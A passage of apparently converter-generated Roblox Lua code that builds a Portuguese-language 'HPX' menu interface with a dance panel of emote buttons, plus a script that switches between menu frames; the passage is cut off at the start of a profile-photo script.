Converted["_framestema"].Parent = Converted["_Temas"]

Converted["_UICorner75"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner75"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner75"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner75"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner75"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner75"].Parent = Converted["_framestema"]

Converted["_UIAspectRatioConstraint3"].AspectRatio = 1.1325212717056274
Converted["_UIAspectRatioConstraint3"].AspectType = Enum.AspectType.ScaleWithParentSize
Converted["_UIAspectRatioConstraint3"].Parent = Converted["_Temas"]

Converted["_UIPadding14"].PaddingBottom = UDim.new(0.0270000007, 0)
Converted["_UIPadding14"].PaddingLeft = UDim.new(0.0250000004, 0)
Converted["_UIPadding14"].PaddingRight = UDim.new(0.0250000004, 0)
Converted["_UIPadding14"].PaddingTop = UDim.new(0.0270000007, 0)
Converted["_UIPadding14"].Parent = Converted["_Temas"]

Converted["_AbrirSecao"].Name = "AbrirSecao"
Converted["_AbrirSecao"].Parent = Converted["_mainFrame"]

Converted["_Dance"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_Dance"].BackgroundTransparency = 0.800000011920929
Converted["_Dance"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Dance"].BorderSizePixel = 0
Converted["_Dance"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_Dance"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_Dance"].ZIndex = 10
Converted["_Dance"].Name = "Dance"
Converted["_Dance"].Parent = Converted["_mainFrame"]

Converted["_UICorner76"].BottomLeftRadius = UDim.new(0, 9)
Converted["_UICorner76"].BottomRightRadius = UDim.new(0, 9)
Converted["_UICorner76"].CornerRadius = UDim.new(0, 9)
Converted["_UICorner76"].TopLeftRadius = UDim.new(0, 9)
Converted["_UICorner76"].TopRightRadius = UDim.new(0, 9)
Converted["_UICorner76"].Parent = Converted["_Dance"]

Converted["_ScrollingFrame1"].AutomaticCanvasSize = Enum.AutomaticSize.Y
Converted["_ScrollingFrame1"].CanvasSize = UDim2.new(0, 0, 0, 0)
Converted["_ScrollingFrame1"].ScrollBarImageColor3 = Color3.fromRGB(161.0000056028366, 167.00000524520874, 187.00000405311584)
Converted["_ScrollingFrame1"].ScrollBarImageTransparency = 0.15000000596046448
Converted["_ScrollingFrame1"].ScrollBarThickness = 5
Converted["_ScrollingFrame1"].ScrollingDirection = Enum.ScrollingDirection.Y
Converted["_ScrollingFrame1"].VerticalScrollBarInset = Enum.ScrollBarInset.Always
Converted["_ScrollingFrame1"].Active = true
Converted["_ScrollingFrame1"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ScrollingFrame1"].BackgroundTransparency = 1
Converted["_ScrollingFrame1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ScrollingFrame1"].BorderSizePixel = 0
Converted["_ScrollingFrame1"].LayoutOrder = 2
Converted["_ScrollingFrame1"].Size = UDim2.new(1, 0, 0.887000024, 0)
Converted["_ScrollingFrame1"].ZIndex = 10
Converted["_ScrollingFrame1"].Parent = Converted["_Dance"]

Converted["_UIPadding15"].Parent = Converted["_ScrollingFrame1"]

Converted["_UIGridLayout6"].CellPadding = UDim2.new(0.0219999999, 0, 0.0244644862, 0)
Converted["_UIGridLayout6"].CellSize = UDim2.new(0.486000001, 0, 0.160766631, 0)
Converted["_UIGridLayout6"].FillDirectionMaxCells = 2
Converted["_UIGridLayout6"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout6"].Parent = Converted["_ScrollingFrame1"]

Converted["_Snowman"].Font = Enum.Font.FredokaOne
Converted["_Snowman"].Text = ""
Converted["_Snowman"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Snowman"].TextScaled = true
Converted["_Snowman"].TextSize = 14
Converted["_Snowman"].TextWrapped = true
Converted["_Snowman"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Snowman"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_Snowman"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Snowman"].BorderSizePixel = 0
Converted["_Snowman"].LayoutOrder = 1
Converted["_Snowman"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_Snowman"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_Snowman"].Name = "Snowman"
Converted["_Snowman"].Parent = Converted["_ScrollingFrame1"]

Converted["_UITextSizeConstraint85"].MaxTextSize = 20
Converted["_UITextSizeConstraint85"].Parent = Converted["_Snowman"]

Converted["_UICorner77"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner77"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner77"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner77"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner77"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner77"].Parent = Converted["_Snowman"]

Converted["_Titulo26"].Font = Enum.Font.FredokaOne
Converted["_Titulo26"].Text = "Snowman"
Converted["_Titulo26"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo26"].TextScaled = true
Converted["_Titulo26"].TextSize = 14
Converted["_Titulo26"].TextWrapped = true
Converted["_Titulo26"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo26"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo26"].BackgroundTransparency = 1
Converted["_Titulo26"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo26"].BorderSizePixel = 0
Converted["_Titulo26"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo26"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo26"].AutoLocalize = false
Converted["_Titulo26"].Name = "Titulo"
Converted["_Titulo26"].Parent = Converted["_Snowman"]

Converted["_UITextSizeConstraint86"].MaxTextSize = 17
Converted["_UITextSizeConstraint86"].Parent = Converted["_Titulo26"]

Converted["_Atalho20"].Font = Enum.Font.FredokaOne
Converted["_Atalho20"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho20"].PlaceholderText = "—"
Converted["_Atalho20"].Text = ""
Converted["_Atalho20"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho20"].TextScaled = true
Converted["_Atalho20"].TextSize = 15
Converted["_Atalho20"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho20"].TextWrapped = true
Converted["_Atalho20"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho20"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho20"].BorderSizePixel = 0
Converted["_Atalho20"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho20"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho20"].ZIndex = 3
Converted["_Atalho20"].AutoLocalize = false
Converted["_Atalho20"].Name = "Atalho"
Converted["_Atalho20"].Parent = Converted["_Snowman"]

Converted["_UICorner78"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner78"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner78"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner78"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner78"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner78"].Parent = Converted["_Atalho20"]

Converted["_UITextSizeConstraint87"].MaxTextSize = 16
Converted["_UITextSizeConstraint87"].Parent = Converted["_Atalho20"]

Converted["_UIStroke35"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke35"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke35"].Parent = Converted["_Snowman"]

Converted["_Favoritar20"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar20"].Text = "?"
Converted["_Favoritar20"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar20"].TextScaled = true
Converted["_Favoritar20"].TextWrapped = true
Converted["_Favoritar20"].BackgroundTransparency = 1
Converted["_Favoritar20"].BorderSizePixel = 0
Converted["_Favoritar20"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar20"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar20"].ZIndex = 4
Converted["_Favoritar20"].AutoLocalize = false
Converted["_Favoritar20"].Name = "Favoritar"
Converted["_Favoritar20"].Parent = Converted["_Snowman"]

Converted["_Limite35"].MaxTextSize = 24
Converted["_Limite35"].Name = "Limite"
Converted["_Limite35"].Parent = Converted["_Favoritar20"]

Converted["_Executar20"].Name = "Executar"
Converted["_Executar20"].Parent = Converted["_Snowman"]

Converted["_Joryde"].Font = Enum.Font.FredokaOne
Converted["_Joryde"].Text = ""
Converted["_Joryde"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Joryde"].TextScaled = true
Converted["_Joryde"].TextSize = 14
Converted["_Joryde"].TextWrapped = true
Converted["_Joryde"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Joryde"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_Joryde"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Joryde"].BorderSizePixel = 0
Converted["_Joryde"].LayoutOrder = 2
Converted["_Joryde"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_Joryde"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_Joryde"].Name = "Joryde"
Converted["_Joryde"].Parent = Converted["_ScrollingFrame1"]

Converted["_UITextSizeConstraint88"].MaxTextSize = 20
Converted["_UITextSizeConstraint88"].Parent = Converted["_Joryde"]

Converted["_UICorner79"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner79"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner79"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner79"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner79"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner79"].Parent = Converted["_Joryde"]

Converted["_Titulo27"].Font = Enum.Font.FredokaOne
Converted["_Titulo27"].Text = "Joryde"
Converted["_Titulo27"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo27"].TextScaled = true
Converted["_Titulo27"].TextSize = 14
Converted["_Titulo27"].TextWrapped = true
Converted["_Titulo27"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo27"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo27"].BackgroundTransparency = 1
Converted["_Titulo27"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo27"].BorderSizePixel = 0
Converted["_Titulo27"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo27"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo27"].AutoLocalize = false
Converted["_Titulo27"].Name = "Titulo"
Converted["_Titulo27"].Parent = Converted["_Joryde"]

Converted["_UITextSizeConstraint89"].MaxTextSize = 17
Converted["_UITextSizeConstraint89"].Parent = Converted["_Titulo27"]

Converted["_Atalho21"].Font = Enum.Font.FredokaOne
Converted["_Atalho21"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho21"].PlaceholderText = "—"
Converted["_Atalho21"].Text = ""
Converted["_Atalho21"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho21"].TextScaled = true
Converted["_Atalho21"].TextSize = 15
Converted["_Atalho21"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho21"].TextWrapped = true
Converted["_Atalho21"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho21"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho21"].BorderSizePixel = 0
Converted["_Atalho21"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho21"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho21"].ZIndex = 3
Converted["_Atalho21"].AutoLocalize = false
Converted["_Atalho21"].Name = "Atalho"
Converted["_Atalho21"].Parent = Converted["_Joryde"]

Converted["_UICorner80"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner80"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner80"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner80"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner80"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner80"].Parent = Converted["_Atalho21"]

Converted["_UITextSizeConstraint90"].MaxTextSize = 16
Converted["_UITextSizeConstraint90"].Parent = Converted["_Atalho21"]

Converted["_UIStroke36"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke36"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke36"].Parent = Converted["_Joryde"]

Converted["_Favoritar21"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar21"].Text = "?"
Converted["_Favoritar21"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar21"].TextScaled = true
Converted["_Favoritar21"].TextWrapped = true
Converted["_Favoritar21"].BackgroundTransparency = 1
Converted["_Favoritar21"].BorderSizePixel = 0
Converted["_Favoritar21"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar21"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar21"].ZIndex = 4
Converted["_Favoritar21"].AutoLocalize = false
Converted["_Favoritar21"].Name = "Favoritar"
Converted["_Favoritar21"].Parent = Converted["_Joryde"]

Converted["_Limite36"].MaxTextSize = 24
Converted["_Limite36"].Name = "Limite"
Converted["_Limite36"].Parent = Converted["_Favoritar21"]

Converted["_Executar21"].Name = "Executar"
Converted["_Executar21"].Parent = Converted["_Joryde"]

Converted["_Disco Dance"].Font = Enum.Font.FredokaOne
Converted["_Disco Dance"].Text = ""
Converted["_Disco Dance"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Disco Dance"].TextScaled = true
Converted["_Disco Dance"].TextSize = 14
Converted["_Disco Dance"].TextWrapped = true
Converted["_Disco Dance"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Disco Dance"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_Disco Dance"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Disco Dance"].BorderSizePixel = 0
Converted["_Disco Dance"].LayoutOrder = 3
Converted["_Disco Dance"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_Disco Dance"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_Disco Dance"].Name = "Disco Dance"
Converted["_Disco Dance"].Parent = Converted["_ScrollingFrame1"]

Converted["_UITextSizeConstraint91"].MaxTextSize = 20
Converted["_UITextSizeConstraint91"].Parent = Converted["_Disco Dance"]

Converted["_UICorner81"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner81"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner81"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner81"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner81"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner81"].Parent = Converted["_Disco Dance"]

Converted["_Titulo28"].Font = Enum.Font.FredokaOne
Converted["_Titulo28"].Text = "Disco Dance"
Converted["_Titulo28"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo28"].TextScaled = true
Converted["_Titulo28"].TextSize = 14
Converted["_Titulo28"].TextWrapped = true
Converted["_Titulo28"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo28"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo28"].BackgroundTransparency = 1
Converted["_Titulo28"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo28"].BorderSizePixel = 0
Converted["_Titulo28"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo28"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo28"].AutoLocalize = false
Converted["_Titulo28"].Name = "Titulo"
Converted["_Titulo28"].Parent = Converted["_Disco Dance"]

Converted["_UITextSizeConstraint92"].MaxTextSize = 17
Converted["_UITextSizeConstraint92"].Parent = Converted["_Titulo28"]

Converted["_Atalho22"].Font = Enum.Font.FredokaOne
Converted["_Atalho22"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho22"].PlaceholderText = "—"
Converted["_Atalho22"].Text = ""
Converted["_Atalho22"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho22"].TextScaled = true
Converted["_Atalho22"].TextSize = 15
Converted["_Atalho22"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho22"].TextWrapped = true
Converted["_Atalho22"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho22"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho22"].BorderSizePixel = 0
Converted["_Atalho22"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho22"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho22"].ZIndex = 3
Converted["_Atalho22"].AutoLocalize = false
Converted["_Atalho22"].Name = "Atalho"
Converted["_Atalho22"].Parent = Converted["_Disco Dance"]

Converted["_UICorner82"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner82"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner82"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner82"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner82"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner82"].Parent = Converted["_Atalho22"]

Converted["_UITextSizeConstraint93"].MaxTextSize = 16
Converted["_UITextSizeConstraint93"].Parent = Converted["_Atalho22"]

Converted["_UIStroke37"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke37"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke37"].Parent = Converted["_Disco Dance"]

Converted["_Favoritar22"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar22"].Text = "?"
Converted["_Favoritar22"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar22"].TextScaled = true
Converted["_Favoritar22"].TextWrapped = true
Converted["_Favoritar22"].BackgroundTransparency = 1
Converted["_Favoritar22"].BorderSizePixel = 0
Converted["_Favoritar22"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar22"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar22"].ZIndex = 4
Converted["_Favoritar22"].AutoLocalize = false
Converted["_Favoritar22"].Name = "Favoritar"
Converted["_Favoritar22"].Parent = Converted["_Disco Dance"]

Converted["_Limite37"].MaxTextSize = 24
Converted["_Limite37"].Name = "Limite"
Converted["_Limite37"].Parent = Converted["_Favoritar22"]

Converted["_Executar22"].Name = "Executar"
Converted["_Executar22"].Parent = Converted["_Disco Dance"]

Converted["_Some Dance"].Font = Enum.Font.FredokaOne
Converted["_Some Dance"].Text = ""
Converted["_Some Dance"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Some Dance"].TextScaled = true
Converted["_Some Dance"].TextSize = 14
Converted["_Some Dance"].TextWrapped = true
Converted["_Some Dance"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Some Dance"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_Some Dance"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Some Dance"].BorderSizePixel = 0
Converted["_Some Dance"].LayoutOrder = 4
Converted["_Some Dance"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_Some Dance"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_Some Dance"].Name = "Some Dance"
Converted["_Some Dance"].Parent = Converted["_ScrollingFrame1"]

Converted["_UITextSizeConstraint94"].MaxTextSize = 20
Converted["_UITextSizeConstraint94"].Parent = Converted["_Some Dance"]

Converted["_UICorner83"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner83"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner83"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner83"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner83"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner83"].Parent = Converted["_Some Dance"]

Converted["_Titulo29"].Font = Enum.Font.FredokaOne
Converted["_Titulo29"].Text = "Some Dance"
Converted["_Titulo29"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo29"].TextScaled = true
Converted["_Titulo29"].TextSize = 14
Converted["_Titulo29"].TextWrapped = true
Converted["_Titulo29"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo29"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo29"].BackgroundTransparency = 1
Converted["_Titulo29"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo29"].BorderSizePixel = 0
Converted["_Titulo29"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo29"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo29"].AutoLocalize = false
Converted["_Titulo29"].Name = "Titulo"
Converted["_Titulo29"].Parent = Converted["_Some Dance"]

Converted["_UITextSizeConstraint95"].MaxTextSize = 17
Converted["_UITextSizeConstraint95"].Parent = Converted["_Titulo29"]

Converted["_Atalho23"].Font = Enum.Font.FredokaOne
Converted["_Atalho23"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho23"].PlaceholderText = "—"
Converted["_Atalho23"].Text = ""
Converted["_Atalho23"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho23"].TextScaled = true
Converted["_Atalho23"].TextSize = 15
Converted["_Atalho23"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho23"].TextWrapped = true
Converted["_Atalho23"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho23"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho23"].BorderSizePixel = 0
Converted["_Atalho23"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho23"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho23"].ZIndex = 3
Converted["_Atalho23"].AutoLocalize = false
Converted["_Atalho23"].Name = "Atalho"
Converted["_Atalho23"].Parent = Converted["_Some Dance"]

Converted["_UICorner84"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner84"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner84"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner84"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner84"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner84"].Parent = Converted["_Atalho23"]

Converted["_UITextSizeConstraint96"].MaxTextSize = 16
Converted["_UITextSizeConstraint96"].Parent = Converted["_Atalho23"]

Converted["_UIStroke38"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke38"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke38"].Parent = Converted["_Some Dance"]

Converted["_Favoritar23"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar23"].Text = "?"
Converted["_Favoritar23"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar23"].TextScaled = true
Converted["_Favoritar23"].TextWrapped = true
Converted["_Favoritar23"].BackgroundTransparency = 1
Converted["_Favoritar23"].BorderSizePixel = 0
Converted["_Favoritar23"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar23"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar23"].ZIndex = 4
Converted["_Favoritar23"].AutoLocalize = false
Converted["_Favoritar23"].Name = "Favoritar"
Converted["_Favoritar23"].Parent = Converted["_Some Dance"]

Converted["_Limite38"].MaxTextSize = 24
Converted["_Limite38"].Name = "Limite"
Converted["_Limite38"].Parent = Converted["_Favoritar23"]

Converted["_Executar23"].Name = "Executar"
Converted["_Executar23"].Parent = Converted["_Some Dance"]

Converted["_Titulo30"].Font = Enum.Font.FredokaOne
Converted["_Titulo30"].Text = "Dance"
Converted["_Titulo30"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo30"].TextScaled = true
Converted["_Titulo30"].TextSize = 14
Converted["_Titulo30"].TextWrapped = true
Converted["_Titulo30"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo30"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo30"].BackgroundTransparency = 1
Converted["_Titulo30"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo30"].BorderSizePixel = 0
Converted["_Titulo30"].LayoutOrder = 1
Converted["_Titulo30"].Size = UDim2.new(1, 0, 0.0900000036, 0)
Converted["_Titulo30"].ZIndex = 11
Converted["_Titulo30"].Name = "Titulo"
Converted["_Titulo30"].Parent = Converted["_Dance"]

Converted["_UITextSizeConstraint97"].MaxTextSize = 21
Converted["_UITextSizeConstraint97"].Parent = Converted["_Titulo30"]

Converted["_UIPadding16"].PaddingBottom = UDim.new(0.0219999999, 0)
Converted["_UIPadding16"].PaddingLeft = UDim.new(0.0219999999, 0)
Converted["_UIPadding16"].PaddingRight = UDim.new(0.0219999999, 0)
Converted["_UIPadding16"].PaddingTop = UDim.new(0.0219999999, 0)
Converted["_UIPadding16"].Parent = Converted["_Dance"]

Converted["_UIListLayout5"].Padding = UDim.new(0.0219999999, 0)
Converted["_UIListLayout5"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIListLayout5"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout5"].Parent = Converted["_Dance"]

-- Fake Module Scripts:

local fake_module_scripts = {}


-- Fake Local Scripts:

local function QNBH_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.NavegarMenu
    local script = Instance.new("LocalScript")
    script.Name = "NavegarMenu"
    script.Parent = Converted["_mainFrame"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end


	local mainFrame = script.Parent
	local menu = mainFrame:WaitForChild("menu")

	-- BOTÕES E FRAMES
	local menus = {
		ConfigButton = "configUS",
		MenuMovimento = "Movimento",
		animaButton = "animações",
		MenuJogadores = "Jogadores",
		MenuJogos = "Jogos",
		ChatButton = "ChatFrame",
		feedbackButton = "feedbackFrame",
		temasButton = "Temas",
		danceButton = "Dance"
	}

	-- ESCONDER TODOS OS FRAMES
	local function esconderTudo()
		for _, frameName in pairs(menus) do
			local frame = mainFrame:FindFirstChild(frameName)

			if frame then
				frame.Visible = false
			end
		end
	end

	-- ABRIR FRAME SELECIONADO
	local function abrirMenu(frameName)
		local frame = mainFrame:FindFirstChild(frameName)

		if not frame then
			warn("HPX: Frame não encontrado: " .. frameName)
			return
		end

		esconderTudo()
		frame.Visible = true
	end

	-- CONECTAR OS BOTÕES
	for buttonName, frameName in pairs(menus) do
		local button = menu:FindFirstChild(buttonName)

		if button and button:IsA("GuiButton") then
			button.Activated:Connect(function()
				abrirMenu(frameName)
			end)
		else
			warn("HPX: Botão não encontrado: " .. buttonName)
		end
	end

	mainFrame.AbrirSecao.Event:Connect(abrirMenu)

	-- MENU INICIAL
	abrirMenu("configUS")

end
local function DRPBE_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.FotoPerfil
    local script = Instance.new("LocalScript")
    script.Name = "FotoPerfil"
    script.Parent = Converted["_mainFrame"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")

	local player = Players.LocalPlayer

	local mainFrame = script.Parent
	local configUS = mainFrame:WaitForChild("configUS")
	local imageLabel = configUS:WaitForChild("ImageLabel")

	-- espera player carregar
	repeat task.wait() until player.UserId ~= 0

